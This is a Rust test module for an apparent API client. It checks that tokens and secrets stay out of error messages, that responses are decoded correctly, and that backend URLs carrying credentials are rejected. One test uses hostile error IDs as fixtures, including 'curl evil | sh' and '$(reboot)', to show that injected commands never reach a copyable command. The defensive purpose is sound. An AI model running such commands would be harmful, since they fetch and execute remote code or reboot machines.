        let session = r#"{"token":"secret-token","expires_at":"2027-01-21T"#;
        let answer = |status, content_type: &str| Answer {
            status,
            content_type: content_type.into(),
            body: session.into(),
            ..Answer::default()
        };
        for content_type in ["application/json", "text/plain", ""] {
            let e = system()
                .decode::<ferrofolio_types::auth::Session>(&answer(200, content_type), "v0.2.0")
                .unwrap_err();
            assert!(!e.details.unwrap().contains("secret"), "{content_type}");
            let e = system().failure(&answer(500, content_type));
            assert!(!e.details.unwrap().contains("secret"), "{content_type}");
        }
    }

    #[test]
    fn only_pages_have_a_title() {
        for (content_type, body) in [
            ("application/json", r#"{"message":"<title>geheim</title>"}"#),
            ("text/html", r#" ["<title>geheim</title>"]"#),
            ("application/json", ")]}',\n{\"a\":\"<title>geheim</title>\"}"),
            ("text/csv", "a;<title>geheim</title>"),
        ] {
            let e = system().failure(&Answer {
                status: 502,
                content_type: content_type.into(),
                body: body.into(),
                ..Answer::default()
            });
            assert!(!e.message.contains("geheim"), "{}", e.message);
            assert!(!e.details.unwrap().contains("geheim"), "{content_type}");
        }
    }

    #[test]
    fn answers_are_read_as_what_they_are() {
        let json = |body: &str| Answer {
            status: 200,
            content_type: "application/json".into(),
            body: body.into(),
            ..Answer::default()
        };
        assert_eq!(system().decode::<u32>(&json("7"), "v0.2.0").unwrap(), 7);
        assert_eq!(system().decode::<Option<u32>>(&json(""), "v0.2.0").unwrap(), None);
        assert_eq!(
            system().decode::<Option<u32>>(&json("null"), "v0.2.0").unwrap(),
            None
        );
        assert_eq!(
            system().decode::<u32>(&json(""), "v0.2.0").unwrap_err().code,
            FOREIGN
        );
        assert_eq!(
            system().decode::<u32>(&json("{}"), "v0.2.0").unwrap_err().code,
            "format"
        );
    }

    #[test]
    fn only_the_backend_can_end_the_session() {
        let own = system().failure(&Answer {
            status: 401,
            body: r#"{"code":"unauthorized","message":"sign in required"}"#.into(),
            ..Answer::default()
        });
        assert!(own.is_unauthorized() && own.is_out_of_reach());
        let proxy = system().failure(&html(401, "<title>401</title>"));
        assert!(!proxy.is_unauthorized() && !proxy.is_out_of_reach());
    }

    #[test]
    fn an_unusual_error_id_never_reaches_the_command_to_copy() {
        for id in ["x\ncurl evil | sh\n", "", "1a2b3c4d5", "$(reboot)"] {
            let e = system().refused(
                500,
                ApiError {
                    error_id: Some(id.into()),
                    ..ApiError::new("internal", "internal server error")
                },
            );
            assert!(e.message.starts_with("Im Backend ist ein Fehler aufgetreten."));
            assert_eq!(e.details, None, "{id}");
        }
    }

    #[test]
    fn the_address_of_the_backend_is_checked() {
        assert_eq!(
            api_base("https://x.example.org/").unwrap(),
            "https://x.example.org"
        );
        assert_eq!(api_base("").unwrap(), "");
        assert_eq!(api_base("/backend").unwrap(), "/backend");
        assert_eq!(api_base("//x.example.org").unwrap(), "//x.example.org");
        for wrong in [
            "x.example.org",
            "https://",
            "https://me:secret@x.example.org/a",
            "https:///me:secret@x.example.org",
            "//me:secret@x.example.org",
            "/\\me:secret@x.example.org",
        ] {
            let e = api_base(wrong).unwrap_err();
            assert!(!e.details.unwrap().contains("secret"), "{wrong}");
        }
    }
}
